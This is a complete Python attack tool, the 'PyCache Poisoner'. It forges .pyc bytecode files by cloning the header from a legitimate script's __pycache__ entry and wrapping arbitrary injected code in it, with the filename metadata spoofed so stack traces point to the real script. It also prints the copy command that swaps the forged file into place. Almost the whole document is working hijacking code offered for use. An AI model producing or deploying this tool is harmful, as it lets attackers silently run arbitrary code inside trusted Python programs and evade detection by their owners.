#!/usr/bin/python3
import marshal
import importlib.util
import os
import sys
import argparse

def get_header(target_script):
    """Steals the 16-byte header from the existing __pycache__ file."""
    pycache_path = importlib.util.cache_from_source(target_script)
    if not os.path.exists(pycache_path):
        print(f"[-] Error: No cache found at {pycache_path}")
        print("[!] Run the target script once to generate a valid header.")
        sys.exit(1)
    
    with open(pycache_path, 'rb') as f:
        return f.read(16)

def generate_poison(target, payload_text, output):
    """Compiles the payload and wraps it in the stolen header."""
    header = get_header(target)
    
    # Compile the payload. We set the 'filename' metadata to the target
    # so that stack traces look like they are coming from the real script.
    try:
        code_obj = compile(payload_text, target, 'exec')
        payload_bytes = marshal.dumps(code_obj)
    except Exception as e:
        print(f"[-] Failed to compile payload: {e}")
        sys.exit(1)

    with open(output, 'wb') as f:
        f.write(header)
        f.write(payload_bytes)
    
    print(f"[+] Poisoned bytecode generated successfully!")
    print(f"[+] Output: {os.path.abspath(output)}")
    print(f"[*] To deploy: cp {output} {importlib.util.cache_from_source(target)}")

def main():
    parser = argparse.ArgumentParser(
        description="PyCache Poisoner: Generate malicious .pyc files by cloning headers.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Example:\n  python3 hijacker.py tool.py --payload 'print(\"pwned\")'\n  python3 hijacker.py tool.py --file exploit.py"
    )

    parser.add_argument("target", help="Path to the legitimate .py script you want to hijack")
    
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-p", "--payload", help="Raw python code string to inject")
    group.add_argument("-f", "--file", help="Path to a .py file containing the payload logic")
    
    parser.add_argument("-o", "--output", default="poisoned.pyc", 
                        help="Where to save the forged .pyc (default: poisoned.pyc)")

    args = parser.parse_args()

    # Determine the payload source
    if args.file:
        if not os.path.exists(args.file):
            print(f"[-] Payload file {args.file} not found.")
            sys.exit(1)
        with open(args.file, 'r') as f:
            final_payload = f.read()
    else:
        final_payload = args.payload

    generate_poison(args.target, final_payload, args.output)

if __name__ == "__main__":
    main()
